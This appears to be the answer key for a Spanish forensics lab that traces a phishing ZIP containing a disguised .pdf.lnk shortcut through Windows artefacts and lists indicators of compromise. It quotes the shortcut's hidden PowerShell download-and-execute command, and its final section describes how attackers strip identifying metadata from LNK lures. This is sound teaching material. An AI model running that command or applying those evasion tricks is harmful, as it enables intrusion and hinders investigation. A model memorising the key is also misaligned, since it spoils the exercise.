# Solucionario · Laboratorio 15 (no incluir en lab-15.zip)

**0. Comprobación previa.** `sha256sum -c SHA256SUMS.txt` da OK. Hay 1 fila de RBCmd, 8 LNK, 15 entradas de Jump Lists y 467 filas del extracto de la `$MFT`.

**1. Ficheros borrados entre el 1 y el 4 de noviembre.** Solo **uno**. La papelera de lferrer (carpeta `S-1-5-21-…-1104`) contiene un único par, `$I7K2Q9M.zip` y `$R7K2Q9M.zip`:
- **Ruta original:** `C:\Users\lferrer\Downloads\FRA-2026-1187.zip`.
- **Tamaño:** 2.418 bytes.
- **Borrado:** **02/11/2026 a las 09:12:30.44 UTC**.

Encaja con la `$MFT`: `$R7K2Q9M.zip` es la entrada **214522**, creada a las 09:03:51.88, que es la descarga. Al ir a la papelera el fichero se renombra, pero conserva su entrada, sus fechas y su flujo `Zone.Identifier` (`HostUrl=https://atalaya-docs.example/liq/FRA-2026-1187.zip`). El `$I` es la entrada 214545, de 118 bytes (28 de cabecera más 45 caracteres Unicode de ruta).

Lo que la papelera no dice: los borrados con Mayúsculas+Supr, o los que hace un programa, no pasan por ella. Los ficheros cifrados del 04/11 tampoco se borraron, se renombraron (laboratorio 6).

**2. Contenido del ZIP.**
- **Qué contiene:** un único fichero, **`FRA-2026-1187.pdf.lnk`**, de 4.712 bytes (2.278 comprimidos). No hay ningún PDF.
- **Huella del LNK:** SHA-256 `20af1409…6b338a`, que es el indicador H-06.
- **La doble extensión:** la extensión real es **`.lnk`**, un acceso directo. Windows **oculta siempre** la extensión `.lnk`, aunque la opción de mostrar extensiones esté activada, así que Lucía vio `FRA-2026-1187.pdf` con un icono de documento. Es el engaño clásico de los LNK maliciosos.
- **La fecha del ZIP:** 27/10 **19:41:04** sin zona horaria. Es la hora local del equipo que creó el ZIP, con resolución de 2 segundos. Al extraerlo en PC-CONTA03 (hora de Madrid, UTC+1) Windows la convirtió en **18:41:04 UTC**, que es la modificación que muestra la `$MFT` del fichero extraído.

**3. Análisis del LNK** (cualquiera de las dos filas `FRA-2026-1187.pdf.lnk` de LECmd, que son el mismo fichero):

| Campo | Valor |
| --- | --- |
| Destino | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` |
| Argumentos | `-w hidden -ep bypass -enc SQBFAFgAIAAoAE4AZQB3AC0A…` (ventana oculta, sin política de ejecución, comando en Base64) |
| Icono | `%SystemRoot%\System32\imageres.dll`, una biblioteca de iconos del sistema |
| Equipo (NetBIOS) | **`desktop-tr7a91k`** |
| MAC | **`08:00:27:5e:1c:4a`** |
| Creación (TrackerCreatedOn) | **27/10/2026 18:40:58 UTC** |
| Volumen del atacante | número de serie `4E2A91C3` |

- **El comando decodificado:** `IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.23/s.ps1')` (laboratorio 14).
- **Las fechas del destino** (07/12/2019 09:09:48 y 452.608 bytes) son las de `powershell.exe` **en la máquina del atacante**, no en la de Lucía. Lo mismo la entrada 97316 de la `$MFT`, que no existe con ese contenido en PC-CONTA03.
- **Cuándo se fabricó:** el tracker se creó a las 18:40:58 y el LNK se guardó unos segundos después. El ZIP lo redondeó a 18:41:04. Seis días antes del ataque.
- **Qué dice la MAC:** el prefijo **08:00:27** (OUI) está asignado a PCS Systemtechnik y es el que usa **Oracle VirtualBox** en sus tarjetas de red virtuales. El anzuelo se fabricó en una **máquina virtual**.
- **Bonus:** los dos `Droid` del tracker son GUID de tipo 1. Contienen la misma MAC en sus últimos 12 caracteres y una marca de tiempo propia.

**4. Ruta de ejecución.** **`C:\Users\lferrer\AppData\Local\Temp\Temp1_FRA-2026-1187.zip\FRA-2026-1187.pdf.lnk`**.
- **Por qué esa ruta:** al hacer doble clic en un fichero **dentro de un ZIP abierto con el Explorador**, Windows lo extrae primero a una carpeta temporal `Temp1_<nombre del zip>` y lo abre desde allí.
- **En la `$MFT`:** la carpeta y el LNK son las entradas 214527 y 214528, de las **09:05:18.66**.
- **Modificación del LNK extraído:** 27/10 18:41:04, heredada del ZIP. Tiene `Copied = True` y `uSecZeros = True`.
- **Sin marca de Internet:** a diferencia del ZIP, el LNK extraído **no** tiene flujo `Zone.Identifier` (`HasAds = False`). No heredó la marca, y por eso Windows no mostró ningún aviso al abrirlo. El capítulo 16 vuelve sobre esto.

**5. Número de ejecuciones: dos.**
- **En este laboratorio:** el extracto de la `$MFT` tiene **dos parejas** de `__PSScriptPolicyTest_*.ps1/.psm1` borradas, a las **09:05:21.55** y a las **09:05:48.70**. PowerShell crea una pareja cada vez que arranca.
- **En otros laboratorios:**
  - dos 4688 de `powershell.exe` con padre `explorer.exe` y los argumentos del LNK, a las **09:05:20** y a las **09:05:47** (laboratorio 14);
  - el Prefetch `POWERSHELL.EXE-DE2751F1.pf`, con esas dos ejecuciones (laboratorio 10);
  - dos parejas de 400/4104 de la cuna de descarga (laboratorio 14).
- **Lo que no sirve:** los LNK de Recent. Windows **no** crea entradas recientes al abrir un acceso directo, así que el doble clic sobre el `.pdf.lnk` no deja rastro en Recent ni en las Jump Lists.

Coincide con el relato de Lucía: «le di dos veces y no pasó nada».

**6. Actividad de la mañana del 02/11 (UTC; hora de Madrid = UTC+1).**

| Hora UTC | Artefacto | Hecho |
| --- | --- | --- |
| 08:52:13.64 | LNK `Liquidaciones_Octubre_2026.lnk` y `Documents.lnk`; Jump List de Excel (entrada 41, 38 usos) y del Explorador | Abre `Documents\Liquidaciones_Octubre_2026.xlsx` con Excel (1.384.112 bytes, modificado el 30/10) |
| 09:03:51.88-09:03:52.20 | `$MFT` (entrada 214522) | Se crea `Downloads\FRA-2026-1187.zip`, 2.418 bytes, con marca de Internet |
| 09:04:07.55 | LNK `FRA-2026-1187.zip.lnk` (creado) y `Downloads.lnk` (modificado); Jump List del Explorador (entrada 117, 1 uso) | Abre el ZIP con el Explorador. El destino del LNK es la entrada 214522 |
| 09:05:18.66 | `$MFT` (214527-214528) | Extracción a `Temp1_FRA-2026-1187.zip\FRA-2026-1187.pdf.lnk`: primer doble clic |
| 09:05:21.55 | `$MFT` (214529-214530) | Arranca el primer PowerShell |
| 09:05:48.70 | `$MFT` (214534-214535) | Arranca el segundo PowerShell (segundo doble clic) |
| 09:12:30.44 | Papelera (`$I7K2Q9M.zip`) | Borra el ZIP |

- **Entre las 08:30 y las 08:52** no hay actividad de ficheros en Recent ni en las Jump Lists; solo los temporales de Office y Outlook en `Temp`.
- **Después:** hasta el 04/11 a las 08:03:51, cuando abre la nota `LEEME_TINTAROJA.txt` del Escritorio con el Bloc de notas (LNK, Jump List del Bloc de notas y del Explorador), no hay más entradas.
- **Para completar:** el clic en el enlace del correo (09:03:41) y la descarga están en el historial de Edge (laboratorio 16).

**7. Indicadores de compromiso para compartir.**

| Tipo | Indicador | Duración |
| --- | --- | --- |
| Hash del LNK | SHA-256 `20af14099bd6f37960b295108bc0f54fc0a6c7943001a62e19ff3185036b338a` | Muy corta: cualquier cambio en los argumentos lo altera |
| Hash del ZIP | SHA-256 del listado | Muy corta |
| Nombres | `FRA-2026-1187.zip`, `FRA-2026-1187.pdf.lnk` | Muy corta: cambian en cada campaña |
| Red | `atalaya-docs.example`, `http://198.51.100.23/s.ps1` | Corta: el atacante cambia de dominio e IP |
| Comportamiento | LNK que apunta a `powershell.exe` con `-w hidden -ep bypass -enc`, icono de `imageres.dll`, dentro de un ZIP | Media: técnica reutilizable, buena para reglas |
| Entorno del atacante | `MachineID` = **`desktop-tr7a91k`**, MAC **`08:00:27:5e:1c:4a`**, número de serie de volumen `4E2A91C3`, Droids del tracker | **Larga**: se mantienen mientras el atacante reutilice su máquina virtual |

- **Los más duraderos:** los del **entorno de fabricación** (nombre NetBIOS, MAC y número de serie del volumen). El atacante cambia el comando, el nombre del fichero y la infraestructura en cada campaña, pero rara vez reinstala su máquina. Es la parte alta de la pirámide del dolor.
- **Uso práctico:** una regla YARA sobre los bytes de `desktop-tr7a91k` y `0800275e1c4a` en ficheros LNK. Así encontraron Levante Offset y Atalaya sus propios anzuelos (15.1).

**Para profundizar (respuesta esperada).**
- **Qué queda de tu equipo:** el nombre NetBIOS en `MachineID`, la MAC en los Droids, el número de serie de tu volumen C:, las fechas y el tamaño de tu `notepad.exe`, y a veces tu nombre de usuario en las rutas del `PropertyStoreDataBlock`.
- **Cómo evitarlo:**
  - crear el LNK por programa (por ejemplo, con `pylnk3` o una librería similar) sin `TrackerDataBlock` y sin `LinkInfo`;
  - editar o poner a cero esos bloques después;
  - fabricarlo en una máquina virtual desechable con nombre y MAC aleatorios.

  Los grupos que lo hacen dejan, a cambio, LNK «demasiado limpios», lo que también es una señal.
